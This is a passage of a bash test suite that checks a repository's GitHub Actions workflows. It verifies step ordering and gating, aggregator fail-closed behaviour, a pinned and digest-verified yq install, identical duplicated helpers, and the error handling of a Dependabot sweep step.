            fail "ci workflow: the Guidance touch gate step should run node scripts/check-guidance-touch.js gated on if: github.event_name == 'pull_request' — got: $(tr '\n' ' ' < "$touch_facts")"
        fi
    else
        fail "ci workflow: no step in the checks job runs node scripts/check-guidance-touch.js at all"
    fi

    local step_names="$TEST_DIR/ci-workflow-step-names.txt"
    local step_names_err="$TEST_DIR/ci-workflow-step-names.err"
    if ! workflow_step_names "$wf" "checks" > "$step_names" 2> "$step_names_err"; then
        fail "ci workflow: could not read the checks job's step names — $(head -1 "$step_names_err")"
    else
        # S3: under this script's own `set -euo pipefail`, a bare
        # `var=$(grep ... | head -1 | cut ...)` aborts the WHOLE suite the
        # moment grep finds no match (pipefail propagates grep's exit 1, and
        # an unguarded assignment's own exit status IS that pipeline's) —
        # exactly the case this assertion exists to catch (the step deleted
        # outright). `|| touch_line=""` keeps the failure local: a FAIL line
        # here, not a suite that dies mid-run with no "Results:" line at all
        # (the regression 9dc9a99 originally fixed, recurring in this one
        # spot).
        local touch_line manifest_line
        touch_line=$(grep -nxF -- "Guidance touch gate" "$step_names" | head -1 | cut -d: -f1) || touch_line=""
        manifest_line=$(grep -nxF -- "Section manifest covers every guidance heading" "$step_names" | head -1 | cut -d: -f1) || manifest_line=""
        if [[ -n "$touch_line" && -n "$manifest_line" && "$touch_line" -gt "$manifest_line" ]]; then
            pass "ci workflow: the Guidance touch gate step exists and runs after the manifest coverage step"
        else
            fail "ci workflow: expected a 'Guidance touch gate' step after 'Section manifest covers every guidance heading' — got touch at line ${touch_line:-missing}, manifest at line ${manifest_line:-missing}"
        fi
    fi

    # S3 regression: on a scratch mutation of the REAL ci.yml with the
    # "Guidance touch gate" step deleted outright, confirm the guarded
    # assignment above reaches a normal FAIL-shaped verdict rather than
    # aborting the whole run under `set -euo pipefail` (the regression
    # 9dc9a99 originally fixed, recurring in this one spot: an unguarded
    # `var=$(grep ... | head -1 | cut ...)` dies the instant grep finds no
    # match, taking this suite down with it before it ever prints
    # "Results:").
    local no_touch_step_wf="$TEST_DIR/ci-no-touch-step.yml"
    if ! node -e '
const fs = require("node:fs");
const YAML = require(process.argv[1] + "/node_modules/yaml");
const doc = YAML.parseDocument(fs.readFileSync(process.argv[2], "utf8"));
const steps = doc.getIn(["jobs", "checks", "steps"]);
const idx = steps.items.findIndex((s) => s.get && s.get("name") === "Guidance touch gate");
if (idx === -1) {
  console.error("no Guidance touch gate step found to delete");
  process.exit(1);
}
steps.items.splice(idx, 1);
fs.writeFileSync(process.argv[3], doc.toString());
' "$REPO_ROOT" "$wf" "$no_touch_step_wf" 2>"$TEST_DIR/ci-no-touch-step.err"; then
        fail "ci workflow: S3 fixture setup could not delete the Guidance touch gate step — $(head -1 "$TEST_DIR/ci-no-touch-step.err")"
    else
        local no_touch_step_names="$TEST_DIR/ci-no-touch-step-names.txt"
        workflow_step_names "$no_touch_step_wf" "checks" > "$no_touch_step_names" 2>/dev/null
        local s3_out s3_rc=0
        s3_out=$(bash -c '
            set -euo pipefail
            touch_line=$(grep -nxF -- "Guidance touch gate" "$1" | head -1 | cut -d: -f1) || touch_line=""
            manifest_line=$(grep -nxF -- "Section manifest covers every guidance heading" "$1" | head -1 | cut -d: -f1) || manifest_line=""
            if [[ -n "$touch_line" && -n "$manifest_line" && "$touch_line" -gt "$manifest_line" ]]; then
                echo "PASS"
            else
                echo "FAIL: touch=${touch_line:-missing} manifest=${manifest_line:-missing}"
            fi
        ' _ "$no_touch_step_names" 2>&1) || s3_rc=$?
        if [[ "$s3_rc" == 0 ]] && grep -qF -- "FAIL: touch=missing" <<<"$s3_out"; then
            pass "ci workflow: S3 deleting the Guidance touch gate step reaches a graceful FAIL instead of aborting the script"
        else
            fail "ci workflow: S3 expected a graceful FAIL after deleting the step (exit 0, 'FAIL: touch=missing') — got exit $s3_rc: $(echo "$s3_out" | tr '\n' ' ')"
        fi
    fi

    # S2: scoped to one job at a time — an unscoped workflow_steps
    # concatenates every job's steps in `jobs:` object-key order, so a job
    # ahead of the one under test with its OWN fetch-depth: 0 checkout would
    # let a default-depth checkout pass this assertion by sitting behind it.
    # `checks` runs the touch gate, whose merge-base needs full history;
    # `suite` keeps the full history the integration suite always ran on.
    local depth_job
    for depth_job in checks suite; do
        local steps_facts="$TEST_DIR/ci-workflow-steps-$depth_job.txt"
        local steps_err="$TEST_DIR/ci-workflow-steps-$depth_job.err"
        if ! workflow_steps "$wf" "$depth_job" > "$steps_facts" 2> "$steps_err"; then
            fail "ci workflow: could not parse the $depth_job job's steps — $(head -1 "$steps_err")"
        else
            local first_checkout_depth
            first_checkout_depth=$(awk '$1 ~ /^actions\/checkout@/ { print $3; exit }' "$steps_facts")
            if [[ "$first_checkout_depth" == "0" ]]; then
                pass "ci workflow: the $depth_job job's first checkout is fetch-depth: 0"
            else
                fail "ci workflow: the $depth_job job's first checkout should be fetch-depth: 0 — got '${first_checkout_depth:-none}'"
            fi
        fi
    done

    # THE AGGREGATOR. `test` is the required context, so its shape is the
    # merge gate: it must need both jobs, run under `if: always()` (a skipped
    # required job reads as passing, and `!cancelled()` or the default would
    # skip it on exactly the runs that must fail), check nothing out, and read
    # the needs' results through env: rather than a `${{ }}` in run:.
    local agg="$TEST_DIR/ci-workflow-aggregator.txt" agg_run="$TEST_DIR/ci-workflow-aggregator.sh"
    if ! node -e '
const fs = require("node:fs");
const YAML = require(process.argv[1] + "/node_modules/yaml");
const doc = YAML.parse(fs.readFileSync(process.argv[2], "utf8"));
const job = (doc && doc.jobs && doc.jobs.test) || null;
if (!job) { console.error("no test job"); process.exit(1); }
const needs = [].concat(job.needs || []).map(String).sort();
console.log("name " + String(job.name));
console.log("needs " + needs.join(","));
console.log("if " + (job.if === undefined ? "-" : String(job.if)));
const steps = job.steps || [];
console.log("steps " + steps.length);
for (const st of steps) {
  if (st.uses) console.log("uses " + st.uses);
  for (const [k, v] of Object.entries(st.env || {})) console.log("env " + k + "=" + String(v));
  if (typeof st.run === "string" && /\$\{\{/.test(st.run)) console.log("interpolates");
}
if (steps.length === 1 && typeof steps[0].run === "string") fs.writeFileSync(process.argv[3], steps[0].run);
' "$REPO_ROOT" "$wf" "$agg_run" > "$agg" 2> "$TEST_DIR/ci-workflow-aggregator.err"; then
        fail "ci workflow: no test job to aggregate the required context — $(head -1 "$TEST_DIR/ci-workflow-aggregator.err")"
    else
        if grep -qxF -- "name test" "$agg" && grep -qxF -- "needs checks,suite" "$agg" \
                && grep -qxF -- "if always()" "$agg" && grep -qxF -- "steps 1" "$agg"; then
            pass "ci workflow: the test job is named test, needs exactly suite and checks, runs if: always(), in one step"
        else
            fail "ci workflow: the test job should be named test, need [suite, checks], run if: always() and have one step — got: $(tr '\n' ' ' < "$agg")"
        fi
        if ! grep -q '^uses ' "$agg" && ! grep -qxF -- "interpolates" "$agg" \
                && grep -qxF -- 'env SUITE_RESULT=${{ needs.suite.result }}' "$agg" \
                && grep -qxF -- 'env CHECKS_RESULT=${{ needs.checks.result }}' "$agg"; then
            pass "ci workflow: the aggregator checks nothing out and reads both results through env:, not run:"
        else
            fail "ci workflow: the aggregator should use no action and read SUITE_RESULT/CHECKS_RESULT from needs.*.result via env: only — got: $(tr '\n' ' ' < "$agg")"
        fi
        # Run the aggregator's own body: it must pass only on success/success
        # and fail closed on everything else a need can conclude.
        if [[ -s "$agg_run" ]]; then
            local sr cr want got wrong="" tried=0
            for sr in success failure cancelled skipped ""; do
                for cr in success failure cancelled skipped ""; do
                    want=1; [[ "$sr" == success && "$cr" == success ]] && want=0
                    if SUITE_RESULT="$sr" CHECKS_RESULT="$cr" bash "$agg_run" > /dev/null 2>&1; then got=0; else got=1; fi
                    tried=$((tried + 1))
                    [[ "$got" == "$want" ]] || wrong+=" suite='$sr'/checks='$cr'->$got"
                done
            done
            if [[ "$tried" == 25 && -z "$wrong" ]]; then
                pass "ci workflow: the aggregator passes only when suite and checks are both success (25 combinations)"
            else
                fail "ci workflow: the aggregator must exit 0 only for success/success and 1 otherwise — wrong for:$wrong (tried $tried)"
            fi
        else
            fail "ci workflow: could not extract the aggregator's run: body"
        fi
    fi

    # S2 regression, on a constructed fixture rather than the real ci.yml: a
    # `prep` job ahead of `test` in file order has its OWN fetch-depth: 0
    # checkout, while `test`'s own checkout is default depth. An UNSCOPED
    # workflow_steps call concatenates both jobs' steps and the awk above
    # would report prep's fetch-depth: 0 as if it were the test job's own —
    # a false pass on a `test` job that does NOT actually have the full
    # history the touch gate's merge-base needs. Scoped to "test", it must
    # report the test job's own (default-depth, i.e. "-") checkout instead.
    local two_job_wf="$TEST_DIR/two-job-workflow.yml"
    cat > "$two_job_wf" <<'YAML'
on: push
jobs:
  prep:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@34e114876b0b11c390a56381ad16ebd13914f8d5
        with:
          fetch-depth: 0
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@34e114876b0b11c390a56381ad16ebd13914f8d5
YAML
    local two_job_facts="$TEST_DIR/two-job-workflow-steps.txt"
    local two_job_err="$TEST_DIR/two-job-workflow-steps.err"
    if ! workflow_steps "$two_job_wf" test > "$two_job_facts" 2> "$two_job_err"; then
        fail "ci workflow: S2 two-job fixture failed to parse — $(head -1 "$two_job_err")"
    else
        local two_job_depth
        two_job_depth=$(awk '$1 ~ /^actions\/checkout@/ { print $3; exit }' "$two_job_facts")
        if [[ "$two_job_depth" != "0" ]]; then
            pass "ci workflow: S2 workflow_steps scoped to a job does not leak an earlier job's fetch-depth: 0 checkout"
        else
            fail "ci workflow: S2 workflow_steps test should report the test job's own default-depth checkout, not prep's fetch-depth: 0 — got '$two_job_depth'"
        fi
    fi

    # S5 (the S2 defect surviving in workflow_step_by_run, its sibling
    # helper): a `prep` job ahead of `test` carries its OWN correctly-gated
    # copy of the same `run:` needle, while `test`'s own step is left
    # UNGATED. An unscoped workflow_step_by_run returns the FIRST match
    # across every job in `jobs:` object-key order — prep's decoy — and would
    # report the touch gate as correctly gated even though the real step in
    # `test` sets no `if:` at all. Scoped to "test", it must report the real
    # step's own facts (no `if:`) instead.
    local touch_two_job_wf="$TEST_DIR/two-job-touch-workflow.yml"
    cat > "$touch_two_job_wf" <<'YAML'
on: push
jobs:
  prep:
    runs-on: ubuntu-latest
    steps:
      - name: Guidance touch gate (decoy, correctly gated)
        if: github.event_name == 'pull_request'
        run: node scripts/check-guidance-touch.js
  test:
    runs-on: ubuntu-latest
    steps:
      - name: Guidance touch gate
        run: node scripts/check-guidance-touch.js
YAML
    local touch_two_job_facts="$TEST_DIR/two-job-touch-workflow-facts.txt"
    local touch_two_job_err="$TEST_DIR/two-job-touch-workflow-facts.err"
    if ! workflow_step_by_run "$touch_two_job_wf" "check-guidance-touch.js" test > "$touch_two_job_facts" 2> "$touch_two_job_err"; then
        fail "ci workflow: S5 two-job touch fixture failed to parse — $(head -1 "$touch_two_job_err")"
    else
        if grep -qxF -- "found" "$touch_two_job_facts" && grep -qxF -- "if -" "$touch_two_job_facts"; then
            pass "ci workflow: S5 workflow_step_by_run scoped to a job does not leak an earlier job's decoy gated step"
        else
            fail "ci workflow: S5 workflow_step_by_run test should report the test job's own ungated step (if -), not prep's decoy — got: $(tr '\n' ' ' < "$touch_two_job_facts")"
        fi
    fi
}

# ── Test 7h: the yq install is pinned, verified, retried — and unskewed ────
#
# THE INCIDENT. On 2026-08-20 run 32383649430 (PR #56) lost this step to `wget`
# exit 4 — a network failure — four seconds in, before a test body ran, reding
# a `test` check run while a sibling run of the same context on the same head
# passed. One transient blip, one red CI, nothing to do with the diff.
#
# THE LARGER PROBLEM the incident exposed. The ref was
# `releases/latest/download`: a MUTABLE pointer to a third-party binary that is
# then chmod +x and run as root. That is precisely the trust the fleet's
# SHA-pinning rule exists to constrain — and the rule could not reach it,
# because the rule governs `uses:` and this is a `run:` block. It sat, unnoticed,
# in the repo that HOSTS the rule.
#
# WHAT THIS PINS, and why each assertion is separate from the others:
#   * no run: body anywhere reaches a mutable release ref — the regression;
#   * every yq fetch verifies a sha256 in the same body — a pin without a
#     digest check still trusts whatever the host serves under that tag;
#   * the version is an exact vX.Y.Z and the digest is 64 hex — so a future
#     `YQ_VERSION: latest` cannot satisfy the assertion above by shape alone;
#   * all four copies are byte-identical. The step is duplicated across four
#     workflows rather than factored into a composite action, because a local
#     `uses: ./…` would fail test_bump_workflow's exact-tag pin assertion and
#     widening a security lint to accommodate a refactor is the wrong trade
#     (docs/decisions/0008). Duplication is only safe while it cannot skew, and
#     four copies of a version+digest is exactly the pin-skew hazard this
#     account has been bitten by — so the identity check is what BUYS the
#     duplication, not a tidiness nicety.
test_yq_install_pinned() {
    echo ""
    echo "=== Test: the yq install is version-pinned, digest-verified and retried ==="

    local facts="$TEST_DIR/yq-install-facts.txt"
    local err="$TEST_DIR/yq-install-facts.err"

    if ! yq_install_facts > "$facts" 2> "$err"; then
        fail "yq install: could not parse this repo's workflows — $(head -1 "$err")"
        return
    fi

    # VACUITY GUARD. Three of the four assertions below are about an ABSENCE,
    # and the empty set satisfies every one of them perfectly. A parse that
    # silently yielded nothing would hand back a clean bill of health for files
    # it never opened — so establish first that workflows were read AND that
    # the step being judged was actually found.
    local workflows fetches
    workflows=$(awk '$1 == "workflow"' "$facts" | wc -l)
    fetches=$(awk '$1 == "fetch"' "$facts" | wc -l)
    if [[ "$workflows" -ge 4 && "$fetches" -eq 4 ]]; then
        pass "yq install: parsed $workflows workflows and found all 4 install steps"
    else
        fail "yq install: expected >=4 workflows parsed and exactly 4 yq install steps, got $workflows and $fetches — every assertion below would be vacuous"
        return
    fi

    local mutable
    mutable=$(awk '$1 == "mutable" { print $2 "/" $3 }' "$facts" | tr '\n' ' ' | sed 's/ $//')
    if [[ -z "$mutable" ]]; then
        pass "yq install: no run: body reaches a mutable release ref"
    else
        fail "yq install: a mutable release ref is back in $mutable — 'latest' is whatever the tag points at on the day CI runs, on a binary this step makes executable and runs as root. Pin the version and the digest; see docs/decisions/0008"
    fi

    local unverified
    unverified=$(awk '$1 == "unverified" { print $2 "/" $3 }' "$facts" | tr '\n' ' ' | sed 's/ $//')
    if [[ -z "$unverified" ]]; then
        pass "yq install: every yq fetch checks a sha256 in the same run: body"
    else
        fail "yq install: $unverified downloads yq without checking a sha256 — a version pin alone still trusts whatever the host serves under that tag"
    fi

    # Exact form, not "looks versionish": `latest` and `v4` are both refs that
    # can move under a pin that a laxer check would accept.
    local bad_version bad_digest
    bad_version=$(awk '$1 == "version" && $3 !~ /^v[0-9]+\.[0-9]+\.[0-9]+$/ { print $2 "=" $3 }' "$facts" | tr '\n' ' ' | sed 's/ $//')
    bad_digest=$(awk '$1 == "digest" && $3 !~ /^[0-9a-f]{64}$/ { print $2 "=" $3 }' "$facts" | tr '\n' ' ' | sed 's/ $//')
    if [[ -z "$bad_version" && -z "$bad_digest" ]]; then
        pass "yq install: every copy states an exact vX.Y.Z and a 64-hex sha256"
    else
        fail "yq install: not an exact version and digest — version ${bad_version:-ok}, digest ${bad_digest:-ok}"
    fi

    local distinct
    distinct=$(awk '$1 == "step" { print $3 }' "$facts" | sort -u | wc -l)
    if [[ "$distinct" -eq 1 ]]; then
        pass "yq install: all 4 copies of the step are identical"
    else
        fail "yq install: the 4 copies have drifted into $distinct variants — they carry the pinned version and digest, so a skew means CI, the sync, the drift report and the lock bumper are no longer running the same yq. Edit one and copy it to the other three"
    fi
}

test_yq_preflight() {
    echo ""
    echo "=== Test: every repos.yml reader refuses a yq it cannot use ==="

    setup_yq_stub_dirs

    local script exit_code out fingerprint_before fingerprint_after
    fingerprint_before=$(bare_fleet_fingerprint)

    for script in sync.sh drift-report.sh bump-consumer-locks.sh bump-hook-pin.sh; do
        # ── WRONG FLAVOUR
        out="$TEST_DIR/yq-flavour-${script%.sh}.txt"
        exit_code=0
        GITHUB_REPOSITORY_OWNER=testorg \
        MOCK_BARE_DIR="$TEST_DIR/bare" \
        REPOS_YML="$TEST_DIR/repos.yml" \
        BUMP_REGISTRY="bumporg/agentskills" \
        HOOK_PIN_REPO="pinorg/guidance" \
        PATH="$TEST_DIR/bin-yq-python:$TEST_DIR/bin:$PATH" \
        "$REPO_ROOT/scripts/$script" > "$out" 2>&1 || exit_code=$?

        if [[ $exit_code -eq 2 ]]; then
            pass "yq flavour ($script): refuses the run (exit 2)"
        else
            fail "yq flavour ($script): refuses the run (exit 2) — got $exit_code: $(head -3 "$out")"
        fi
        assert_contains "$out" "does not accept '-o=json -I0'" \
            "yq flavour ($script): names the flag it probed"
        assert_contains "$out" "yq 3.4.3" \
            "yq flavour ($script): quotes what the yq on PATH actually says"
        assert_contains "$out" "mikefarah" \
            "yq flavour ($script): names the yq this repo requires"

        # ── ABSENT
        out="$TEST_DIR/yq-absent-${script%.sh}.txt"
        exit_code=0
        GITHUB_REPOSITORY_OWNER=testorg \
        MOCK_BARE_DIR="$TEST_DIR/bare" \
        REPOS_YML="$TEST_DIR/repos.yml" \
        BUMP_REGISTRY="bumporg/agentskills" \
        HOOK_PIN_REPO="pinorg/guidance" \
        PATH="$TEST_DIR/bin-noyq" \
        "$REPO_ROOT/scripts/$script" > "$out" 2>&1 || exit_code=$?

        if [[ $exit_code -eq 2 ]]; then
            pass "yq absent ($script): refuses the run (exit 2)"
        else
            fail "yq absent ($script): refuses the run (exit 2) — got $exit_code: $(head -3 "$out")"
        fi
        assert_contains "$out" "yq is not on PATH" \
            "yq absent ($script): says which tool is missing"
    done

    # THE CONSEQUENCE, which is what the exit code is protecting against. With
    # an empty exclusion list sync.sh clones and pushes to `repo-excluded`; both
    # runs above must have stopped before discovery ever happened.
    assert_not_contains "$TEST_DIR/yq-flavour-sync.txt" "Scanning repos for" \
        "yq flavour (sync.sh): never reached repo discovery"
    assert_not_contains "$TEST_DIR/yq-absent-sync.txt" "Scanning repos for" \
        "yq absent (sync.sh): never reached repo discovery"
    assert_not_contains "$TEST_DIR/yq-flavour-sync.txt" "repo-excluded" \
        "yq flavour (sync.sh): the excluded repo was never touched"

    fingerprint_after=$(bare_fleet_fingerprint)
    if [[ "$fingerprint_before" == "$fingerprint_after" ]]; then
        pass "yq preflight: eight refused runs wrote nothing to the fleet"
    else
        fail "yq preflight: the fleet was written to by a run with a broken yq"
    fi
}

# ── Test 7k: the helpers the four repos.yml readers each carry a copy of ───
#
# `read_repos_yml` and `pick_diagnostic` are duplicated VERBATIM in sync.sh,
# drift-report.sh, bump-consumer-locks.sh and bump-hook-pin.sh, for the reason
# the yq-preflight comment gives at length: all four are standalone entry
# points, only one of them sources anything today, and a library existing to
# hold two functions would be an abstraction invented for them. The cost of
# that decision is skew, and skew here is silent — an edit that lands in three
# copies and not the fourth changes nothing any other test observes, so it
# ships green and the fourth script keeps the old behaviour until somebody
# reads it.
#
# Nothing asserted this before. `test_yq_install_pinned` above is the only
# other "all four copies are identical" check in the suite and it is about a
# different thing entirely — the yq INSTALL step in four workflow files — so
# the sentence "the four copies must move together", written three times in
# the scripts themselves, was enforced by nobody.
#
# This test compares each file against the others and knows nothing about what
# the helpers should CONTAIN: a deliberate change to `read_repos_yml` is meant
# to fail here once, in the copies not yet moved, and pass as soon as all four
# carry it. The behaviour those helpers must have is asserted elsewhere —
# test_sync_agents_sync_yml_unreadable's noisy-yq leg and
# test_repos_yml_scalars_under_noisy_yq for the stream separation,
# test_yq_preflight for the refusal.
test_shared_repos_yml_helpers_are_identical() {
    echo ""
    echo "=== Test: the helpers duplicated across the four repos.yml readers agree ==="

    local -a readers=(sync.sh drift-report.sh bump-consumer-locks.sh bump-hook-pin.sh)
    local -a digests names
    local helper script body found min_lines n i mismatched

    for helper in read_repos_yml pick_diagnostic; do
        digests=(); names=(); found=0; min_lines=""
        for script in "${readers[@]}"; do
            body=$(sed -n "/^${helper}() {/,/^}/p" "$REPO_ROOT/scripts/$script")
            [[ -n "$body" ]] || continue
            found=$((found + 1))
            n=$(printf '%s\n' "$body" | wc -l)
            [[ -z "$min_lines" || $n -lt $min_lines ]] && min_lines=$n
            names+=("$script")
            digests+=("$(printf '%s\n' "$body" | sha256sum | cut -d' ' -f1)")
        done

        # VACUITY GUARD, and this test needs one more than most: the whole
        # assertion below is "these strings are equal", and the EMPTY STRING
        # equals itself four times over. `sed -n '/^f() {/,/^}/p'` yields
        # nothing at all for a file that has no such function — rename the
        # helper, or break the pattern, and the comparison reports perfect
        # agreement about four things it never read. So establish first that
        # four bodies came back and that none is a stub. The real bodies are
        # tens of lines — 29 and 25 when this was written, and they move as the
        # helpers grow — so the floor is deliberately set far below any
        # legitimate body and far above a degenerate one-line match, rather
        # than at a number that would need maintaining.
        if [[ $found -eq 4 && ${min_lines:-0} -ge 5 ]]; then
            pass "$helper: extracted all 4 copies, shortest body $min_lines lines"
        else
            fail "$helper: extracted $found copies (want 4), shortest ${min_lines:-0} lines (want >= 5) — the comparison below would be vacuous, so it was skipped"
            continue
        fi

        mismatched=""
        for ((i = 1; i < ${#digests[@]}; i++)); do
            [[ "${digests[$i]}" == "${digests[0]}" ]] \
                || mismatched="${mismatched:+$mismatched, }${names[$i]}"
        done
        if [[ -z "$mismatched" ]]; then
            pass "$helper: all 4 copies are byte-identical"
        else
            fail "$helper: ${names[0]}'s copy differs from $mismatched — these four are duplicated verbatim on purpose and must move together; port the change to every copy in the same commit"
        fi
    done
}

test_dependabot_sweep_list_failure() {
    echo ""
    echo "=== Test: dependabot-auto-merge.yml (the sweep's PR listing fails) ==="

    local wf="$REPO_ROOT/.github/workflows/dependabot-auto-merge.yml"
    local body="$TEST_DIR/sweep-step.sh"

    if ! workflow_run_body "$wf" 'app/dependabot' > "$body" 2>"$TEST_DIR/sweep-extract.err"; then
        fail "sweep: could not extract the sweep step — $(cat "$TEST_DIR/sweep-extract.err")"
        return
    fi
    # Executing it is only valid while it is plain bash. A `${{ }}` would be a
    # syntax error here rather than a wrong answer, but say so plainly instead
    # of letting the shell report it.
    if grep -qF '${{' "$body"; then
        fail "sweep: the step now interpolates \${{ }} — extract-and-run no longer models it"
        return
    fi
    if ! bash -n "$body" 2>"$TEST_DIR/sweep-syntax.err"; then
        fail "sweep: the extracted step is not valid bash — $(head -1 "$TEST_DIR/sweep-syntax.err")"
        return
    fi

    # A `gh` whose `pr list` cannot answer: the diagnostic goes to stderr and
    # nothing usable to stdout, which is what real gh does and what made "no
    # open PRs" and "I could not ask" the same empty string.
    mkdir -p "$TEST_DIR/bin-sweepfail"
    cat > "$TEST_DIR/bin-sweepfail/gh" <<'GHSTUB'
#!/usr/bin/env bash
if [[ "${1:-}" == "pr" && "${2:-}" == "list" ]]; then
    echo "gh: Bad credentials (HTTP 401)" >&2
    exit 1
fi
echo "mock gh: unexpected call: $*" >&2
exit 1
GHSTUB
    chmod +x "$TEST_DIR/bin-sweepfail/gh"

    local out="$TEST_DIR/sweep-out.txt" exit_code=0
    # SELF_WORKFLOW: the step's own env now sets it from `github.workflow`;
    # without it here the new empty-SELF_WORKFLOW guard fires first and this
    # test would be asserting about THAT message instead of the listing
    # failure it exists to cover.
    PATH="$TEST_DIR/bin-sweepfail:$PATH" SELF_WORKFLOW="Dependabot auto-merge" bash "$body" > "$out" 2>&1 || exit_code=$?

    if [[ $exit_code -ne 0 ]]; then
        pass "sweep: a failed PR listing exits non-zero"
    else
        fail "sweep: a failed PR listing exits non-zero (got 0): $(cat "$out")"
    fi
    assert_contains "$out" "could not list open Dependabot PRs" \
        "sweep: it says the listing failed"
    # Scoped to the step's own `::error::` line, for the reason above
    # assert_scoped_line: the status is the stub `gh`'s output, and what is
    # under test is the step repeating it, not its mere presence in the log.
    assert_scoped_line "$out" "could not list open Dependabot PRs" "HTTP 401" \
        "sweep: it quotes gh's own reason"
    assert_not_contains "$out" "No open Dependabot PRs" \
        "sweep: it does NOT report an empty sweep it never established"

    # The negative control, and it is what makes the assertions above mean
    # anything: with a `gh pr list` that ANSWERS with an empty list, the very
    # same script must take the quiet branch and exit 0. Without this, a script
    # that failed unconditionally would pass every assertion above.
    mkdir -p "$TEST_DIR/bin-sweepempty"
    cat > "$TEST_DIR/bin-sweepempty/gh" <<'GHSTUB'
#!/usr/bin/env bash
if [[ "${1:-}" == "pr" && "${2:-}" == "list" ]]; then
    exit 0
fi
echo "mock gh: unexpected call: $*" >&2
exit 1
GHSTUB
    chmod +x "$TEST_DIR/bin-sweepempty/gh"

    local ctl="$TEST_DIR/sweep-control.txt" ctl_code=0
    PATH="$TEST_DIR/bin-sweepempty:$PATH" SELF_WORKFLOW="Dependabot auto-merge" bash "$body" > "$ctl" 2>&1 || ctl_code=$?

    if [[ $ctl_code -eq 0 ]]; then
        pass "sweep (control): a genuinely empty listing still exits 0"
    else
        fail "sweep (control): a genuinely empty listing still exits 0 — got $ctl_code: $(cat "$ctl")"
    fi
    assert_contains "$ctl" "No open Dependabot PRs" \
        "sweep (control): an empty listing takes the quiet branch"
    # And the emptiness guard itself: `mapfile <<<""` yields ONE empty element,
    # which would make a genuinely empty list into a bogus PR "number".
    assert_not_contains "$ctl" "Open Dependabot PR(s):" \
        "sweep (control): an empty listing did not become one nameless PR"
}

# ── Test: the sweep step has repository context without a checkout ────────
#
# The job has no checkout (see the workflow header), so on the real runner the
# step's cwd is not a git repository. gh then needs GH_REPO (or --repo) for
# every `gh pr ...` call and otherwise runs git to find a repository, failing
# with "failed to run git: fatal: not a git repository". Every fleet repo's
# scheduled sweep failed that way on 2026-11-13. The tests above run the step
# from inside this repo's checkout with a stub gh that needs no context, which
# is why they never saw it. This one models the runner: the step's own `env:`
# from the YAML, a cwd that is not a git repository, and a gh stub that
# refuses like the real one.
test_dependabot_sweep_repo_context() {
    echo ""
    echo "=== Test: dependabot-auto-merge.yml (the sweep has repo context with no checkout) ==="

    local wf="$REPO_ROOT/.github/workflows/dependabot-auto-merge.yml"
    local body="$TEST_DIR/repoctx-step.sh" envfile="$TEST_DIR/repoctx-env.txt"

    if ! workflow_run_body "$wf" 'app/dependabot' > "$body" 2>"$TEST_DIR/repoctx-extract.err"; then
        fail "sweep repo context: could not extract the sweep step — $(cat "$TEST_DIR/repoctx-extract.err")"
        return
    fi

    # The step's env as the runner would export it: NAME=value lines, with the
    # three expressions this workflow uses replaced by fixed fakes.
    if ! node -e '
const fs = require("node:fs");
const YAML = require(process.argv[1] + "/node_modules/yaml");
const doc = YAML.parse(fs.readFileSync(process.argv[2], "utf8"));
const subs = {
  "github.repository": "example-owner/example-repo",
  "secrets.GITHUB_TOKEN": "dummy-value",
  "github.workflow": "Dependabot auto-merge",
};
for (const spec of Object.values((doc && doc.jobs) || {})) {
  for (const step of (spec && spec.steps) || []) {
    if (typeof step.run !== "string" || !step.run.includes("app/dependabot")) continue;
    for (const [k, v] of Object.entries(step.env || {})) {
      const val = String(v).replace(/\$\{\{\s*([\w.]+)\s*\}\}/g, (m, e) => {
        if (!(e in subs)) { console.error("unmodeled expression: " + e); process.exit(2); }
        return subs[e];
      });
      process.stdout.write(k + "=" + val + "\0");
    }
    process.exit(0);
  }
}
process.exit(1);
' "$REPO_ROOT" "$wf" > "$envfile" 2>"$TEST_DIR/repoctx-env.err"; then
        fail "sweep repo context: could not read the sweep step's env — $(cat "$TEST_DIR/repoctx-env.err")"
        return
    fi

    # gh as the real one behaves with no git repository around it.
    mkdir -p "$TEST_DIR/bin-repoctx"
    cat > "$TEST_DIR/bin-repoctx/gh" <<'GHSTUB'
#!/usr/bin/env bash
if [[ "${1:-}" == "pr" ]]; then
    has_repo=0
    # Only the value the test substitutes for github.repository is a valid
    # repository; anything else fails as real gh does for an unknown repo.
    [[ "${GH_REPO:-}" == "example-owner/example-repo" ]] && has_repo=1
    for a in "$@"; do
        [[ "$a" == "--repo" || "$a" == "-R" ]] && has_repo=1
    done
    if [[ $has_repo -eq 0 ]]; then
        echo "failed to run git: fatal: not a git repository (or any of the parent directories): .git" >&2
        exit 1
    fi
    if [[ "${2:-}" == "list" ]]; then
        exit 0
    fi
fi
echo "mock gh: unexpected call: $*" >&2
exit 1
GHSTUB
    chmod +x "$TEST_DIR/bin-repoctx/gh"

    local nogit; nogit="$(mktemp -d)"
    local -a envargs=()
    local item
    while IFS= read -r -d '' item; do envargs+=("$item"); done < "$envfile"

    # Negative control: the same env minus GH_REPO must be refused by the stub,
    # so the test can fail.
    local ctl="$TEST_DIR/repoctx-control.txt" ctl_code=0
    local -a noenv=()
    for item in "${envargs[@]}"; do [[ "$item" == GH_REPO=* ]] || noenv+=("$item"); done
    (cd "$nogit" && env -u GH_REPO "${noenv[@]}" PATH="$TEST_DIR/bin-repoctx:$PATH" bash "$body") > "$ctl" 2>&1 || ctl_code=$?
    if [[ $ctl_code -ne 0 ]] && grep -qF "not a git repository" "$ctl"; then
        pass "sweep repo context (control): without GH_REPO and without a checkout gh refuses"
    else
        fail "sweep repo context (control): the stub did not refuse without GH_REPO (exit $ctl_code): $(cat "$ctl")"
    fi

    local out="$TEST_DIR/repoctx-out.txt" code=0
    (cd "$nogit" && env -u GH_REPO "${envargs[@]}" PATH="$TEST_DIR/bin-repoctx:$PATH" bash "$body") > "$out" 2>&1 || code=$?
    if [[ $code -eq 0 ]]; then
        pass "sweep repo context: the step exits 0 from a directory that is not a git repository"
    else
        fail "sweep repo context: the step exits 0 from a non-git directory (got $code): $(cat "$out")"
    fi
    assert_contains "$out" "No open Dependabot PRs" \
        "sweep repo context: it reaches the empty-sweep branch with the env the workflow declares"
    rm -rf "$nogit"
}

# ── Test: dependabot-auto-merge.yml no longer merges before CI reports ────
#
# cms-platform#437: `gh pr merge --auto` does not "no-op" when nothing is
# required — gh treats CLEAN/HAS_HOOKS/UNSTABLE as already mergeable and
# merges immediately, `--auto` or not. The fix has two halves, and both are
# asserted here rather than trusted from the diff: the workflow is the single
